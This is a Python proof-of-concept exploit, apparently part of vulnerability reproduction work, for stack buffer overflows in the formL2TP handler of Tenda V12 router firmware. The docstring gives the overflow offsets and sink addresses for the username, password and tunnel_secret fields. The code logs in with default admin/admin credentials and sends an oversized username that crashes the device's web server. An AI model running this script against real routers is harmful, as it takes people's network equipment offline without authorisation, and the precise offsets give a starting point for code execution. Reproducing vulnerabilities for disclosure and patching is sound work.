#!/usr/bin/env python3
"""VULN-v12-bof3-forml2tp -- Tenda V12 V56.1.1.11 /boaform/formL2TP extra stack overflows.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formL2TP @ 0x43bce4 (URL /boaform/formL2TP)

The first formL2TP flaw (VULN-v12-bof-forml2tp) covered the "server" parameter.
The same "add L2TP entry" branch also copies three more boaGetVar values with
strcpy() into fixed-size locals of the same 0x580-byte frame, with no length
check:

  tunnel_secret  strcpy@0x43c0ac -> $fp+0x41d   (guarded by tunnel_auth non-empty,
                                                0x43c05c lbu 0x41c($fp); beqz)
  username       strcpy@0x43c194 -> $fp+0x43e   (unconditional in the add branch)
  password       strcpy@0x43c1e4 -> $fp+0x45d   (unconditional in the add branch)

Frame:   0x43bcf0 addiu $sp, $sp, -0x580
         0x43bcf4 sw $ra, 0x57c($sp)
         0x43bcf8 sw $fp, 0x578($sp)
so the saved $fp ($fp+0x578) is at these distances from each copy destination:
  tunnel_secret : 0x578 - 0x41d = 0x15b = 347 bytes
  username      : 0x578 - 0x43e = 0x13a = 314 bytes
  password      : 0x578 - 0x45d = 0x11b = 283 bytes
(saved $ra at 0x57c is 4 bytes further in each case)

Observed on this image (fresh container per run):
  username=313  -> HTTP 200, Boa alive       | username=314  -> connection closed, Boa dead
  password=282  -> HTTP 200, Boa alive       | password=283  -> connection closed, Boa dead
  tunnel_secret=346 (tunnel_auth=1) -> 200, alive | tunnel_secret=347 -> closed, dead

All three need the same gate as the server overflow: the handler enters the add
branch only when "addL2TP" is non-empty (0x43bebc) and "server" takes the first
unbounded copy at 0x43bf10 (we send a short server=1.2.3.4 so that copy does not
overflow and the flow continues to the other three fields).

The handler requires an admin session (Boa "Auth /boaform/admin" gate, IP-tracked).

Usage:
    python3 poc/vuln-v12-bof3-forml2tp.py --target http://127.0.0.1:56920

Every request carries the X-Repro-Nonce header (from $REPRO_NONCE).
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# Distances from each strcpy destination to the saved $fp slot ($fp+0x578).
OFF_SAVED_FP_USERNAME = 0x578 - 0x43e     # 314
OFF_SAVED_FP_PASSWORD = 0x578 - 0x45d     # 283
OFF_SAVED_FP_TUNNEL = 0x578 - 0x41d       # 347
PATH = "/boaform/formL2TP"

BASE = {"addL2TP": "1", "server": "1.2.3.4"}


def add_fields(**kw):
    d = dict(BASE)
    d.update(kw)
    return d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # control: username boundary-1 (313) -> 200, alive
    r, err = post_form(host, port, PATH, add_fields(server="10.0.0.1", username="A" * (OFF_SAVED_FP_USERNAME - 1)))
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：username=%d 字节（差 1 字节到 saved $fp）→ 200 且 Boa 存活" % (OFF_SAVED_FP_USERNAME - 1),
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # control: password boundary-1 (282)
    r, err = post_form(host, port, PATH, add_fields(server="10.0.0.2", password="A" * (OFF_SAVED_FP_PASSWORD - 1)))
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：password=%d 字节（差 1 字节到 saved $fp）→ 200 且 Boa 存活" % (OFF_SAVED_FP_PASSWORD - 1),
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # control: tunnel_secret boundary-1 (346), requires tunnel_auth non-empty
    r, err = post_form(host, port, PATH,
                       add_fields(server="10.0.0.3", tunnel_auth="1", tunnel_secret="A" * (OFF_SAVED_FP_TUNNEL - 1)))
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：tunnel_secret=%d 字节（tunnel_auth=1，差 1 字节到 saved $fp）→ 200 且 Boa 存活" % (OFF_SAVED_FP_TUNNEL - 1),
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # trigger: username = 314 -> NUL on saved $fp
    r, err = post_form(host, port, PATH, add_fields(server="10.0.0.4", username="A" * OFF_SAVED_FP_USERNAME))
    st = r.status if r is not None else 0
    closed = (r is None) or (st is None) or (st == 0)
    checks.add("触发：username=%d 字节（NUL 落在 saved $fp@fp+0x578）→ 连接无响应断开" % OFF_SAVED_FP_USERNAME,
               closed, "status=%s raw=%d err=%s" % (st, len(r.raw) if r else 0, err or ""))

    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("触发后 Boa 进程死亡（随后的 /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formL2TP extra strcpy sinks: username@0x43c194(fp+0x43e) threshold=314, "
        "password@0x43c1e4(fp+0x45d) threshold=283, tunnel_secret@0x43c0ac(fp+0x41d) threshold=347 "
        "(frame=0x580 saved $fp@0x578); controls username=313/password=282/tunnel_secret=346 -> HTTP 200 alive; "
        "trigger username=314 -> connection closed, later GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formL2TP extra-sink check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
